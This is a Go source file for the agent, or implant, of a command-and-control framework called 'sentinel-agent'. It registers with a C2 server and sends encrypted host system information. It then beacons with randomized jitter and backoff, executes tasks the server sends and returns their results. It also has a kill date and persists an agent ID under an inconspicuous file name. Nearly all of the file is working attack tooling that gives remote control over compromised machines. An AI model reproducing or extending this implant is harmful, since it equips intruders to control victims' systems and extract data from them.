package main

import (
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"log"
	"math/big"
	"os"
	"path/filepath"
	"strings"
	"time"

	"sentinel-agent/comms"
	"sentinel-agent/cryptoutil"
	"sentinel-agent/sysinfo"
	"sentinel-agent/tasks"
)

// Build-time defaults (override with -ldflags "-X main.defaultServer=... -X main.defaultMaster=...")
var (
	defaultServer   = "http://127.0.0.1:8080"
	defaultMaster   = "REPLACE_WITH_MASTER_KEY_HEX"
	defaultSleep    = "5"
	defaultJitter   = "20"
	defaultKillDate = "" // YYYY-MM-DD, empty = disabled
	defaultIDFile   = "" // empty = auto
)

func randID() string {
	b := make([]byte, 12)
	if _, err := rand.Read(b); err != nil {
		return fmt.Sprintf("%d", time.Now().UnixNano())
	}
	return hex.EncodeToString(b)
}

func loadOrCreateID(path string) string {
	if path != "" {
		b, err := os.ReadFile(path)
		if err == nil {
			id := strings.TrimSpace(string(b))
			if len(id) >= 8 {
				return id
			}
		}
	}
	id := randID()
	if path != "" {
		_ = os.MkdirAll(filepath.Dir(path), 0700)
		_ = os.WriteFile(path, []byte(id+"\n"), 0600)
	}
	return id
}

func defaultIDPath() string {
	// stable per-binary location; falls back to temp
	exe, err := os.Executable()
	if err == nil {
		return exe + ".id"
	}
	return filepath.Join(os.TempDir(), ".svc_id")
}

func pastKillDate(kill string) bool {
	kill = strings.TrimSpace(kill)
	if kill == "" {
		return false
	}
	t, err := time.Parse("2006-01-02", kill)
	if err != nil {
		return false
	}
	// kill at end of that day UTC
	return time.Now().UTC().After(t.Add(24 * time.Hour))
}

func jitterSleep(baseSeconds, jitterPercent int) {
	if baseSeconds < 1 {
		baseSeconds = 1
	}
	if jitterPercent <= 0 {
		time.Sleep(time.Duration(baseSeconds) * time.Second)
		return
	}
	minMs := baseSeconds * (100 - jitterPercent) * 10
	maxMs := baseSeconds * (100 + jitterPercent) * 10
	if maxMs <= minMs {
		time.Sleep(time.Duration(baseSeconds) * time.Second)
		return
	}
	span := maxMs - minMs
	n, err := rand.Int(rand.Reader, big.NewInt(int64(span+1)))
	if err != nil {
		time.Sleep(time.Duration(baseSeconds) * time.Second)
		return
	}
	d := time.Duration(minMs+int(n.Int64())) * time.Millisecond
	time.Sleep(d)
}

func main() {
	server := flag.String("server", envOr("C2_SERVER", defaultServer), "C2 server base URL")
	master := flag.String("key", envOr("C2_MASTER_KEY", defaultMaster), "Master key (hex)")
	sleepSec := flag.Int("sleep", envOrInt("C2_SLEEP", atoi(defaultSleep, 5)), "Beacon sleep seconds")
	jitterPct := flag.Int("jitter", envOrInt("C2_JITTER", atoi(defaultJitter, 20)), "Jitter percent")
	insecure := flag.Bool("insecure", envOr("C2_INSECURE", "1") == "1", "Skip TLS verification (for self-signed certs)")
	once := flag.Bool("once", false, "Run a single beacon cycle then exit")
	idFile := flag.String("id-file", envOr("C2_ID_FILE", defaultIDFile), "Path to persist agent ID")
	killDate := flag.String("kill-date", envOr("C2_KILL_DATE", defaultKillDate), "Kill date YYYY-MM-DD (UTC)")
	noPersistID := flag.Bool("no-persist-id", false, "Do not persist agent ID to disk")
	flag.Parse()

	if *master == "" || *master == "REPLACE_WITH_MASTER_KEY_HEX" {
		log.Fatal("master key not set (use -key or build with -ldflags -X main.defaultMaster=...)")
	}
	if pastKillDate(*killDate) {
		os.Exit(0)
	}

	idPath := *idFile
	if idPath == "" && !*noPersistID {
		idPath = defaultIDPath()
	}
	var agentID string
	if *noPersistID {
		agentID = randID()
	} else {
		agentID = loadOrCreateID(idPath)
	}

	state := &tasks.AgentState{Sleep: *sleepSec, Jitter: *jitterPct}
	client := comms.New(*server, *insecure, 30*time.Second)

	registered := false
	failures := 0
	for i := 0; i < 5; i++ {
		if pastKillDate(*killDate) {
			os.Exit(0)
		}
		if err := doRegister(client, *master, agentID, state); err == nil {
			registered = true
			failures = 0
			break
		}
		failures++
		backoffSleep(state.Sleep, failures)
	}

	for {
		if pastKillDate(*killDate) {
			os.Exit(0)
		}
		if !registered {
			if err := doRegister(client, *master, agentID, state); err == nil {
				registered = true
				failures = 0
			} else {
				failures++
			}
		}
		if registered {
			err := beaconOnce(client, *master, agentID, state)
			if err != nil {
				failures++
				if isUnknownAgentErr(err) {
					registered = false
				}
			} else {
				failures = 0
			}
		}
		if *once {
			return
		}
		if failures > 0 {
			backoffSleep(state.Sleep, failures)
		} else {
			jitterSleep(state.Sleep, state.Jitter)
		}
	}
}

func backoffSleep(base, failures int) {
	// exponential backoff capped at 5 minutes, with jitter
	if failures < 1 {
		failures = 1
	}
	sec := base
	for i := 1; i < failures && sec < 300; i++ {
		sec *= 2
	}
	if sec > 300 {
		sec = 300
	}
	jitterSleep(sec, 20)
}

func doRegister(client *comms.Client, master, agentID string, state *tasks.AgentState) error {
	info := sysinfo.Collect(state.Sleep, state.Jitter)
	infoBytes, _ := json.Marshal(info)
	encInfo, err := cryptoutil.Encrypt(master, agentID, infoBytes)
	if err != nil {
		return err
	}
	resp, err := client.Register(agentID, encInfo)
	if err != nil {
		return err
	}
	if resp.Data != "" {
		if plain, err := cryptoutil.Decrypt(master, agentID, resp.Data); err == nil {
			var cfg map[string]interface{}
			if json.Unmarshal(plain, &cfg) == nil {
				if v, ok := cfg["sleep"].(float64); ok && int(v) > 0 {
					state.Sleep = int(v)
				}
				if v, ok := cfg["jitter"].(float64); ok && int(v) >= 0 {
					state.Jitter = int(v)
				}
			}
		}
	}
	return nil
}

func isUnknownAgentErr(err error) bool {
	if err == nil {
		return false
	}
	s := err.Error()
	return strings.Contains(s, "404") || strings.Contains(s, "unknown agent")
}

func beaconOnce(client *comms.Client, master, agentID string, state *tasks.AgentState) error {
	resp, err := client.Beacon(agentID)
	if err != nil {
		return err
	}
	if resp.Data == "" {
		return nil
	}
	plain, err := cryptoutil.Decrypt(master, agentID, resp.Data)
	if err != nil {
		return err
	}
	var payload struct {
		Tasks []tasks.Task `json:"tasks"`
	}
	if err := json.Unmarshal(plain, &payload); err != nil {
		return err
	}
	if len(payload.Tasks) == 0 {
		return nil
	}

	var results []tasks.Result
	shouldExit := false
	for _, t := range payload.Tasks {
		res := tasks.Execute(t, state)
		results = append(results, res)
		if t.Type == "exit" {
			shouldExit = true
		}
	}

	if len(results) > 0 {
		env := map[string]interface{}{"results": results}
		b, _ := json.Marshal(env)
		enc, err := cryptoutil.Encrypt(master, agentID, b)
		if err != nil {
			return err
		}
		_ = client.SendResults(agentID, enc)
	}

	if shouldExit {
		os.Exit(0)
	}
	return nil
}

func envOr(key, def string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return def
}

func envOrInt(key string, def int) int {
	if v := os.Getenv(key); v != "" {
		return atoi(v, def)
	}
	return def
}

func atoi(s string, def int) int {
	var n int
	_, err := fmt.Sscanf(s, "%d", &n)
	if err != nil {
		return def
	}
	return n
}
